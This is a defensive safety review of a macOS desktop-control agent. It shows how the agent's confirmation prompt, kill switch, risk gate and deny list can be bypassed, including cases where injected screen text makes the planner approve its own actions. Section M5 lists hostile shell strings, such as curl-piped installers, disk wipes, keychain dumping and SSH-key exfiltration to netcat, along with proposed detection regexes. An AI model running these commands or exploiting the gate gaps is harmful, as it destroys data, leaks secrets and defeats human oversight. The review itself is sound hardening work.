# Round 1 review: behaviour and safety

Scope: `crates/{types,brain,safety,act,grammar,voice,capture,models,cli}` read end to end, plus the parts of `macos` and `macos-ax` that post input, open apps, speak, grab the screen and run the input tap. Reference: `/home/claude/dl/freefall/src/freefall`.

How findings were confirmed:

- **read**: followed the code path.
- **ran**: a throwaway test outside the repo (`/tmp/vsa-review/tests/{grammar,rules,exec,brain,latency}.rs`, path dependencies on the workspace crates) or the built `vsa` binary. Nothing in the repo was changed.
- Nothing here ran on a Mac. Claims about how macOS treats a posted event are marked **unverified on macOS**.

`cargo test --workspace` passes (603 tests). A 400 000-line generated fuzz plus 200 000 random-byte lines through `parse_line`, `LineParser` (random chunk splits), `parse_all`, `plan_events` and `rule_check` produced no panic; three 3-5 MB lines parse in under a second in total.

Several findings below also exist in the Python reference. They are listed because they are unsafe, not because the port deviates.

## Critical

### C1. The agent can answer its own confirmation prompt

- Where: `crates/safety/src/confirm.rs` `TerminalConfirmer::confirm` / `ask`; `crates/cli/src/run.rs` (drive mode starts with the terminal in front).
- Scenario: drive mode starts right after the user typed `yes` in the terminal, so the terminal has keyboard focus. The planner (for example after reading injected screen text) writes `type "y"` then `press return`. Both pass the gate: with the offline decider they score 0.00 (ran), and the risk question calls typing "low". The keystrokes land in the terminal's input queue. The next command that needs a yes (`press cmd+delete`, a multi-line `type`, a risky click) prints its prompt, `read_line` returns the queued `y`, and the command runs unconfirmed. The same queue also keeps a stray `y` the user typed earlier.
- Second effect of the same design: to answer a prompt in drive mode the user must focus the terminal, so the confirmed `type`/`press return` is posted into the terminal. A confirmed multi-line `type` runs each line as a shell command.
- Confirmed: read (no `tcflush`, no check of who typed, input posted at the HID level is indistinguishable to the tty). Gate scores: ran.
- Fix: before printing the prompt, discard pending terminal input (`tcflush(TCIFLUSH)`) and reject an answer if the arbiter saw any agent-tagged key event since the prompt appeared. Read the answer from `/dev/tty`. In drive mode refuse to post while the agent's own terminal is frontmost, and re-activate the previously frontmost app before running a confirmed command.

### C2. `hold KEY` is a gate-free key press, and held modifiers hide combos from every rule

- Where: `crates/grammar/src/parse.rs:477` `hold_line` (accepts any key, the prompt says "modifiers only"); `crates/safety/src/rules.rs:96` `rule_check` and `:128` `needs_risk_check` (`Hold(Key)` gets neither a rule nor a risk check; rules look at one command at a time); `crates/act/src/plan.rs:64` (typed text carries the held flags).
- Scenarios, all with zero decider calls and no prompt:
  - `hold return` posts a Return key-down: sends the message in a chat box. (`needs_risk=false gate=allow`, ran.)
  - `hold cmd` then `hold delete`: Move to Trash. The always-confirm rule for `cmd+delete` only matches a single `press` line.
  - `hold cmd` then `press delete`: the gate assesses plain `press delete`, not `cmd+delete`. Same for `hold cmd` + `press q`/`w`.
  - `hold cmd` then `type "qw"`: the `Unicode` events are posted with the cmd flag (`input.rs:178` sets flags on a key event with virtual key 0), so text is delivered as command-modified key events. The gate sees harmless typing. (Flags: read and ran; effect in apps unverified on macOS.)
- Confirmed: ran (`rules.rs`, `exec.rs` scratch tests) and read.
- Fix: reject `hold`/`release` of non-modifier keys in the parser. Make the gate stateful in `finalize` (it runs in order): keep the held set, evaluate `press` and `hold` against `held ∪ keys` for `CONFIRM_COMBOS` and for the safe-key shortcut, and treat `type` with cmd/control/option held as a `press` of those combos (or refuse it). In the executor, never put cmd/control/option flags on `Unicode` events.

## High

### H1. A command still runs after an interrupt (or stop) that arrives while it is being assessed or confirmed

- Where: `crates/brain/src/dispatch.rs:111` checks `halted()` only before the assessment; nothing is checked between `finalize` (`:153`) and `perform` (`:178`).
- Scenario: `click 5 5` is queued, the risk check takes up to 5 s (2.5 s primary + fallback) or the prompt waits up to 60 s. The user grabs the mouse (interrupt) or presses Esc twice in that window. The click is still handed to the sink; only the following lines are "skipped: interrupted". On interrupt the pointer has moved, the user is mid-action, and the executor does not look at the interrupt flag at all. On stop, only the sink's own check stands between the flag and the OS.
- Confirmed: ran (`brain.rs` tests B, C, D: `EXEC click 5 5 left` after the flag was set).
- Fix: re-check `self.sh.halted()` immediately before `perform` and record `(skipped: interrupted)`. Race `finalize` against the stop flag so a pending prompt is abandoned as "no".

### H2. Held keys stay down for up to a minute after the kill switch

- Where: `crates/brain/src/turn.rs:420` (`provider.stream(..).await`), `dispatch.rs:153` (`finalize`), `brain.rs:276` (`verify_done`), `brain.rs:324` and `run.rs` `settle`, `step_turn` waiting on `early`: none of these awaits is raced against `StopFlag`. Release happens only when the loop next reaches a check.
- Scenario: `hold cmd` ran; the next line waits at a confirmation prompt, or the next turn waits for response headers. The user presses Esc twice at t=3 s. cmd is released at t=61.5 s (prompt) or t=46.5 s (provider); until then the user's own typing is command-modified. In the provider case the run also ends as `error`, not `stopped`.
- Confirmed: ran (`latency.rs`: `0ns EXEC hold cmd`, `61.5s RELEASE cmd`).
- Fix: release from the place that triggers the stop, not from the loop: give `StopFlag` a waker (or poll it in a small task that owns a release handle to the sink), and wrap every await in `run_task`/`play_turn`/`dispatch` in `select!` with a `stopped()` future so the run unwinds within one poll interval.

### H3. Three ways to exit with keys or the mouse button still down

- Where: `crates/cli/src/run.rs:224` (second Ctrl-C calls `std::process::exit`); no handler for SIGTERM/SIGHUP anywhere (`grep`); root `Cargo.toml:49` `panic = "abort"` in release.
- Scenario: because of H2 the first Ctrl-C often appears to do nothing, so the user presses it again: the process exits without running `SinkGuard`. Closing the terminal window (SIGHUP) or `kill` does the same. In a release build any panic aborts, so `SinkGuard::drop`, the `catch_unwind` in the capture thread and the one in the tap callback never run. Result: cmd/shift or the left button stays logically down until the user presses that key.
- Confirmed: read.
- Fix: on the second Ctrl-C, on SIGTERM and on SIGHUP, post `release_all` first (a process-wide release handle shared with the sink), then exit. Install a panic hook that does the same, or drop `panic = "abort"`.

### H4. The kill switch is only checked at start-up

- Where: `crates/cli/src/run.rs:310` keeps `_tap` and never looks at it again; `crates/macos/src/imp/tap.rs` re-enables the tap only when a "disabled" event arrives and exposes no health state.
- Scenario: the tap stops delivering events mid-run (the system disables it and the re-enable does not take, Input Monitoring is revoked, or Secure Event Input is on because a password field or a terminal with secure keyboard entry has focus: key events then never reach session taps). Esc twice does nothing and the agent keeps acting. The design rule is "no kill switch = no acting". (Secure-input behaviour unverified on macOS.)
- Confirmed: read.
- Fix: add `InputTap::is_healthy()` (`CGEventTapIsEnabled`, thread alive, `IsSecureEventInputEnabled() == false`) and have acting modes check it before every dispatch through a `BrainDeps` hook, or trigger `StopFlag` from a watchdog when it turns false.

### H5. `press space` (and `tab`, `escape`) skip the risk check, so Tab then Space presses any button unseen

- Where: `crates/safety/src/rules.rs:22` `SAFE_KEYS`, `:128` `needs_risk_check`.
- Scenario: `press tab` (repeated) moves focus to "Send", "Delete" or "Place order"; `press space` activates it. Neither line reaches the decider (`needs_risk=false`, ran). The comment "cannot send, delete or buy" is wrong for space. `press escape` discards a dialog's unsaved input the same way. `cmd+a` followed by ordinary typing replaces a whole document with one low-risk `type`.
- Confirmed: ran (rules scratch test), read.
- Fix: remove `space` from `SAFE_KEYS`; risk-check `tab`-then-activate by giving the decider the last 4 commands (already in the context) only works if `space` is assessed at all. Take `cmd+a` out of `SAFE_COMBOS` or mark the next `type`/`delete` as needing a check.

### H6. A slow or failing decider silently degrades the risk gate to keyword matching, which scores pixel clicks and Return as 0

- Where: `crates/safety/src/gate.rs:99` `risk` (2.5 s timeout, then fallback); `crates/cli/src/wiring.rs:166` (fallback is always `LocalDecider`); `wiring.rs:81` (a missing key replaces the primary with `local` too).
- Scenario: the screenshot-carrying risk call takes longer than 2.5 s, or errors. `LocalDecider` cannot see the screen: `click 640 360` on a Send/Pay/Delete button and `press return` in a message box score 0.00 unless the task text happens to contain a keyword (ran: `press return`, `press cmd+return`, `press cmd+q` all `risk=Some(0.0)`). The command runs with no prompt. This is fail-open on exactly the path the design calls fail-closed.
- Confirmed: ran and read.
- Fix: when the primary decider was configured and failed, treat pointer clicks, `press return`/`enter` combos, `press #N` and `hold mouse` as `Confirm` in acting modes instead of asking the keyword heuristic; keep the heuristic only for dry-run. Print a visible warning in live modes when the session starts with the `local` decider.

## Medium

### M1. The brain executes `Verdict::Confirm` in acting modes

- Where: `crates/brain/src/dispatch.rs:178-194`: any verdict other than `Deny` reaches `perform`; `Confirm` is only annotated "would ask user".
- Scenario: a gate that cannot ask (`can_ask: false`, the dry-run setting) is wired to a live sink, by an embedder or a future CLI mode. Every risky command runs. With today's CLI wiring `can_ask == mode.acts()`, so this is latent.
- Confirmed: ran (`brain.rs` test A, drive mode: `EXEC click 5 5 left`).
- Fix: in `dispatch`, treat `Confirm` as `Deny` when `cfg.mode.acts()`.

### M2. A reply cut off at `max_tokens` executes its truncated last line

- Where: `crates/brain/src/turn.rs:224-228` (`parser.flush()` at stream end); providers end cleanly on `message_stop` / `[DONE]` whatever the stop reason.
- Scenario: the reply hits the 600-token limit inside `click 640 80`. The tail `click 640 8` is a valid line and runs at the wrong place; `wait 1000` becomes `wait 100`, `press cmd+q` becomes `press cmd`. (Quoted text is safe: an unterminated quote is rejected.)
- Confirmed: ran (`flush` on those tails returns commands).
- Fix: surface the stop reason from the providers (`stop_reason: max_tokens`, `finish_reason: length`) and drop the unterminated tail in that case; or never execute an unterminated tail and feed it back as "cut off".

### M3. Lines that parse into something a reader would not expect

- Where: `crates/grammar/src/parse.rs` `press_line:452`, `wait_line:432`, `string_line:516`, `move_line`, `drag_line`.
- Scenarios (all ran):
  - `press return to send` and `press enter key` press Return (everything after the first word is dropped when there is no `+`).
  - `press cmd q`, `press ctrl c`, `press shift tab` press the modifier alone and drop the main key silently.
  - `wait 5 seconds`, `wait 2 s`, `wait 3 minutes` wait 5, 2 and 3 **milliseconds** (only `5s` without a space is seconds).
  - Lower-case prose runs: `type the address into the bar` types that sentence; `done with step 1, now clicking` and `finish typing the email` end the turn as done; `open the door` tries to open "the door".
  - Trailing words are ignored: `move 10 20 and click`, `drag 1 2 3 4 5 6`.
- Fix: require the argument list to be fully consumed for `press`, `move`, `double`, `drag`, `scroll`, `wait`, `hold`; parse `N unit` with a space for `wait`; accept `press cmd q` as a combo or reject it; require quotes for `type`, `open` and non-empty `done` (reject bare text with a reason the model can act on).

### M4. Control characters in typed text bypass the line-break rule

- Where: `crates/safety/src/rules.rs:101` checks only `\n` and `\r`; `parse.rs` `string_line` allows any control character in `type` (it forbids them only for `open` and labels).
- Scenario: `type "ok\u{3}"`. U+0003 is the character of the keypad Enter key, bound to `insertNewline:` in the standard key bindings, so it can submit a field without the "multiline text presses Return" prompt. U+000B, U+0085, U+2028, tab (moves focus) and DEL/BS also pass with `rule=-` (ran). (Effect in apps unverified on macOS.)
- Fix: in the parser reject control characters other than `\n`, `\r`, `\t` in `type`; in `rule_check` treat `\t`, U+0003, U+000B, U+000C, U+0085, U+2028, U+2029 like a line break.

### M5. Dangerous shell text that passes `rule_check`

- Where: `crates/safety/src/rules.rs:13` `DENY_PATTERN`, `:60` `undo_obfuscation`.
- Passed with `rule=-` and, with the offline decider, `gate=allow risk=0.00` (ran): `rm -r ~/Documents` (no `-f` is needed for one's own files), `rm -R -- /`, `{rm,-rf,/}`, `rm -r$'f' /`, `su$@do reboot`, `s${x}udo reboot`, `$(echo su)do ls`, `sh -c "$(curl -fsSL URL)"` (the usual installer form), `bash <(curl URL)`, `curl x | /bin/sh`, `curl x | env sh`, `curl x | python3`, `curl x | tee a | sh`, `eval "$(curl x)"`, `dd of=/dev/disk0 if=/dev/zero` (order swapped), `dd bs=1m if=...`, `cat /dev/zero > /dev/disk2`, `newfs_hfs /dev/disk2`, `diskutil secureErase`, `diskutil apfs deleteContainer`, `diskutil\ eraseDisk`, `csrutil authenticated-root disable`, `spctl --master-disable`, `chmod -R 000 ~`, `mv ~ /dev/null`, `> ~/.zshrc`, `doas reboot`, `security dump-keychain -d`, `cat ~/.ssh/id_rsa | nc host 4444`.
- Also by construction: text split over two `type` lines (`type "su"`, `type "do reboot"`) is never seen whole.
- Fix: accept that a deny list cannot be complete and add a structural rule: when the frontmost app (or target app) is a terminal emulator, every `type` is `Confirm` and `press return` is `Confirm`. Extend the list for the cheap cases: `rm` with any recursive flag, `\bdd\b.*\bof=/dev/`, `> /dev/(r)?disk`, `newfs_`, `diskutil\s+\S*(erase|delete|reformat)`, `csrutil\s+.*disable`, `spctl\s+--master-disable`, `(curl|wget)\b.*\|\s*\S*(sh|python\d*|perl|ruby)\b`, `(sh|bash|zsh)\s+(-c\s+)?["']?\$\(\s*(curl|wget)`, `<\(\s*(curl|wget)`, `\beval\b.*(curl|wget)`. Normalise `$@`, `${...}`, `$'..'` and brace lists before matching, and run the check on the concatenation of consecutive `type` commands in a turn.

### M6. Benign text that is hard-denied (no way to confirm)

- Where: same pattern; `Deny` cannot be overridden by the user.
- Denied (ran): `how do I use sudo on a mac?`, `What does rm -rf do?`, `Sudo Room meeting`, `mkfs`, `why is csrutil disable needed for dtrace?`, `the curl | sh pattern is risky`, ``use `dd if=` carefully``, `rm -f -verbose-notes.txt`, `my favourite emoticon is :(){`. Typing a search query, a chat message or documentation that mentions these words fails every time, and the model only gets "denied: dangerous shell text".
- Related: with the offline decider `press delete` (plain Backspace) scores 1.00 and asks every time, because the key is named "delete" (ran).
- Fix: make these `Confirm` unless the frontmost app is a terminal (then `Deny`); anchor patterns at command position (start of text or after `;`, `&`, `|`, `(`, newline). Exclude the key name of `press` lines from the keyword heuristic.

### M7. Raw escape sequences from model, app and speech text reach the terminal

- Where: `crates/cli/src/presenters.rs:22` `Printer::line` writes text unfiltered. Sources: `say: {text}`, `> {line}` for every command (`quote` escapes only `\ " \n \r \t`), `x denied`, `state: paused (confirm: …)`, `result: … {summary}`, `heard: {transcript}`, `model error: {provider text}`, guide `point at …: {label}`.
- Scenario: injected screen text makes the planner write `say "\x1b]0;…\x07\x1b[2J…"`. `say` is never gated; the bytes clear the screen, set the title, or use OSC 52 to write the clipboard. Lines printed just before a confirmation prompt can hide or restyle it. The prompt itself strips control characters but not bidi overrides (U+202E), so the shown command can read differently from the one that runs.
- Confirmed: ran (`printf 'say "\033]0;owned\007\033[2Jhi"\n' | vsa parse` prints the raw ESC bytes); read.
- Fix: one sanitiser in `Printer::line` and `prompt_text`: replace C0/C1 controls (except the `\n` the printer adds) and the format characters already listed in `macos-ax/src/text.rs` with `\u{..}` escapes. Reject control characters in `say`/`note`/`done` in the parser.

### M8. The planner keeps acting on a stale screenshot when capture fails

- Where: `crates/brain/src/turn.rs:353-362` takes `feed.newest()` with no age check; capture errors are only visible through `Capturer::last_error`, which the CLI prints after the run.
- Scenario: Screen Recording is revoked, the display sleeps or the grabber starts failing mid-run in drive mode. Every remaining turn plans on the last kept frame and posts real clicks at coordinates from an old screen.
- Confirmed: read.
- Fix: in acting modes refuse to start a turn when `now - max(frame.t, verified_t)` exceeds a bound (for example 3 s); end the run with an error that carries the capture error.

### M9. The "interactive yes" and the y/N prompts accept piped input

- Where: `crates/cli/src/run.rs:231` `ask_yes`; `crates/safety/src/confirm.rs:59`. No `is_terminal` check anywhere.
- Scenario: `echo yes | vsa run --mode drive --live --text …` starts acting with nobody at the keyboard; later lines of the pipe answer confirmations.
- Confirmed: read.
- Fix: acting modes require `stdin.is_terminal()`; read both answers from `/dev/tty`.

### M10. `--frames` is accepted with acting modes

- Where: `crates/cli/src/args.rs:156` `validate_run` has no rule for it.
- Scenario: `vsa run --mode drive --live --frames old.png …` posts real input at coordinates taken from a replayed image.
- Confirmed: read.
- Fix: reject `--frames` when `mode.acts()`.

### M11. A stopped run can be reported as done (exit 0) or as an error (exit 1)

- Where: `crates/brain/src/brain.rs:228` returns `Done` on `Step::EarlyDone` without looking at the stop flag; a provider wait that ends in an error after a stop reports `Error`.
- Scenario: Esc twice during the overlapped `step_done`; the answer is p=0.9; the run prints `result: done` and exits 0. Scripts that rely on exit code 3 miss the stop.
- Confirmed: ran (`brain.rs` test E: `status=done … stopped=true`; `latency.rs`: `status=error`).
- Fix: check `sh.stop.is_stopped()` first in the `EarlyDone`, `Played(Err)` and timeout arms and after the loop.

### M12. `hold mouse right` followed by a click makes the executor forget the held button

- Where: `crates/act/src/executor.rs:92-93` (`track`: any `MouseUp` clears `held.button`); `crates/act/src/plan.rs:47` (click and drag plan a full down/up while a button is held).
- Scenario: `hold mouse right`, `click 10 10 left`. `held()` now says "none" and `release_all()` returns nothing (ran), but the right button was never released. `CgEventBackend` still has it in `buttons`, so later moves are posted as right-drags. Stop, interrupt and run end do not release it.
- Confirmed: ran (`exec.rs` scratch test).
- Fix: in `track`, clear `held.button` only when the released button equals the held one. In `plan_events`, refuse `click`/`double`/`drag`/`hold mouse` while a button is held ("release mouse first").

### M13. With `--voice --speak` the agent hears itself

- Where: `crates/cli/src/run.rs:361-367` and `voice_session`; `SpeechPresenter::is_speaking` is never used.
- Scenario: a `say` line (model text, possibly steered by screen content) is spoken, picked up by the microphone, transcribed, judged "addressed" and started as a new task or pushed into the running task's "User said" context.
- Confirmed: read.
- Fix: drop audio chunks (or mark utterances ignored) while speech is playing and for a short tail after it.

### M14. An interrupt does not cancel the command that is running

- Where: `crates/act/src/executor.rs:135` `run_live` checks only `StopFlag`.
- Scenario: the user takes over during `wait 10000` or a long `type`; the command runs to its end (10 s, ran) before the turn notices.
- Fix: pass the interrupt flag to the executor and treat it like stop inside `sleep_checked` and between events (release what the command itself pressed).

### M15. Confirmation prompt details

- Where: `crates/safety/src/confirm.rs`.
- (a) After the 60 s timeout the blocking stdin read stays alive; the next line the user types (their answer to the following prompt) is consumed by it and lost, so that prompt times out as "no". (b) A new `BufReader` per prompt drops whatever the previous one buffered. (c) For `press #12` the prompt shows only `press #12`: the user approves without seeing the element's role and name. (d) In drive mode the user's own `y` + Return sets the interrupt flag, so every confirmed turn loses its remaining lines.
- Confirmed: read.
- Fix: one long-lived line reader task that the confirmer talks to over a channel; add the element description (untrusted, sanitised) to the prompt; ignore input-tap activity while a prompt is open.

## Low

### L1. No bound on commands per turn

`crates/brain/src/turn.rs` queues every line of a reply. A runaway or steered reply can run about a hundred commands against one screenshot before the next observation. Read. Fix: stop dispatching after N (for example 8) commands in a turn and add feedback.

### L2. Background mode: a stale-plan interrupt waits for the user to be idle

`brain.rs:441` `wait_for_idle` uses `Activity::idle_for`, which the arbiter updates in `Takeover::Ignore` too. In background mode the user is expected to keep working, so after a `needs_replan` interrupt the run stalls until they pause for 1.5 s or the deadline hits. Read. Fix: skip the idle wait when the interrupt came from the replan watch or when takeover is `Ignore`.

### L3. The Anthropic key can follow a redirect to another host

`crates/models/src/http.rs:24` uses reqwest's default redirect policy; reqwest strips `Authorization` on a cross-host redirect but not the custom `x-api-key` header. Read. Fix: `.redirect(Policy::none())`.

### L4. Predictable temp file for the `screencapture` fallback

`crates/macos/src/cli_grab.rs:80`: `$TMPDIR/vsa-grab-<pid>-<n>.png`, written by `screencapture` (follows symlinks, default mode). Harmless with macOS's per-user `TMPDIR`, exploitable when `TMPDIR` is shared: another user can pre-create the path to read screenshots or feed a fake one. Read. Fix: create a 0700 directory with a random name once and write inside it.

### L5. Untrusted text enters prompts unquoted in three places

`crates/brain/src/decide.rs:137` puts the frontmost app's name into feedback inside plain quotes without escaping; `prompt.rs` joins transcripts and notes with ` | ` without escaping newlines, so a transcript with a line break can forge a `Feedback:` line. Read. Fix: pass all three through `quote()` and mark the app name as untrusted.

### L6. Unbounded buffers

`LineParser::buffer` and `Produced::text` grow with a stream that never sends a newline; `check_status` reads an error body of any size. Bounded only by the 120 s run deadline. Read. Fix: cap the pending line (reject at, say, 16 KiB), cap the error body at 64 KiB.

### L7. `scroll` amounts and `inspect`/`highlight`/`circle` sizes have no upper bound

`scroll 5 5 0 2147483647` is accepted and becomes one scroll event of about 53 million lines; `highlight 0 0 2147483647 2147483647` reaches the overlay. No panic found (`Rect::area` and `inspect::crop` use i64), but `Rect::contains` adds `x + w` in i32. Ran. Fix: bound DX/DY to a few screens and W/H/R to the frame size in the parser.

### L8. Voice: a missing final transcript drops the next instant command

`crates/cli/src/run.rs:86` `voice_action`: `awaiting_final` is cleared only by a `Final`. When an utterance fired `Intent` but its final transcription failed or came back empty (`pipeline.rs` `finish` sends `Ignored` or nothing), the flag stays set and the next utterance's `Final` for an instant command ("scroll down") is treated as "already ran". Read. Fix: clear the flag on `Ignored` and when the started task ends.

### L9. `` press ` `` does not round-trip

`format_command` gives ``press ` `` and `clean_line` strips the backtick, so the canonical line is rejected on re-parse (ran, fuzz). The design promises that `line` round-trips. Fix: spell the key `grave`/`backtick` in the canonical form.

### L10. Logs keep everything the agent typed and read

`runs/*.jsonl` (default: relative to the current directory) stores typed text, field values from the accessibility table and the full context. Files are 0600 and a newly created folder 0700, but an existing folder keeps its mode and a project folder may be synced or committed. Read. Fix: default to a per-user state directory and say so in `--help`.

### L11. Tests: gaps and one test that only holds in debug builds

- No test for: stop or interrupt arriving during `assess`/`finalize` (H1), release latency after stop (H2), `Confirm` in an acting mode (M1), stop during early done (M11), `hold` of a non-modifier key or combos split over `hold` + `press` (C2), `type` with a modifier held, a click while a button is held (M12), a truncated tail at stream end beyond "a tail without newline still runs" (which asserts the unsafe behaviour of M2), escape bytes in terminal output, piped stdin.
- `capturer::tests::grabber_panic_is_contained` passes only with unwinding; the release profile aborts (H3).
- `rules::tests::safe_keys_and_combos_skip_the_risk_check` asserts that `space` and `tab` are unchecked (H5), and `commands_that_skip_the_risk_check` asserts the same for `Hold(Key)` (C2): both encode the bug.
- `loop_tests::interrupt_stops_the_turn…` runs in dry-run, a mode in which the CLI never raises the interrupt flag; there is no drive-mode interrupt test with a live-style sink.

## Checked and fine

- Guide mode: every line outside `allowed_in_guide` is refused in both the producer and the dispatcher, for `run` and `run_lines` (ran); no allowed verb reaches `CommandSink::execute`.
- Gate order: `assess` (rules, then risk) and `finalize` are always called before `perform`, in command order, including instant commands; a denied command never reaches the sink; an aborted assessment task counts as deny.
- Lines after `done` in a reply are never queued; a provider error mid-stream drops queued commands and the partial line; a truncated SSE stream (no `message_stop` / `[DONE]`) is an error, not a clean end.
- Early done: the held turn dispatches nothing before the verdict (`hold` gate in `drain`); dropping the turn aborts its assessment tasks and the request.
- Dropping the run future (deadline, caller timeout) releases what the executor tracked, also mid-drag (ran). Executor held state follows posted events for keys.
- Decider timeouts exist on every path (gate 2.5 s per decider, brain 8 s, voice 5 s). A hanging decider cannot hang a run past its deadline.
- Voice: a failed, slow, NaN or missing decider answer is "not addressed"; `Ignored` and `Partial` never start a task; the CLI always passes a decider.
- `finalize` with no confirmer, closed stdin, read error or timeout is `Deny`; `--no-confirm` leaves deny rules in force.
- No shell anywhere: `open`, `say`, `screencapture` and the `command:` STT backend use argv. `open` only launches a resolved `.app` path from the fixed app folders or shows an existing folder in Finder; names starting with `-`, URLs and file paths to non-folders do not resolve. `say` gets its text on stdin. The STT temp WAV is `create_new` + 0600 and removed on drop; the child is killed on timeout.
- API keys: read at call time, never stored in `Debug`-printed structs, scrubbed from HTTP error bodies and transport errors, absent from the JSONL log and terminal output; `doctor` prints variable names only.
- Accessibility text is cleaned (controls, bidi and zero-width characters, 200 chars) and quoted in prompts; roles come from an allow list; secure fields are skipped.
- Parser: no panic on arbitrary input; integers are range-checked through f64 before the cast; non-ASCII digits are not numbers; negative and out-of-frame points are rejected; unterminated quotes are rejected at `flush`; element ids are checked against this turn's table.
- CLI flag rules: an acting mode without `--live`, `--live` without an acting mode, `--target-app` outside background and more than one input source are all refused; acting modes refuse to start without the input tap.
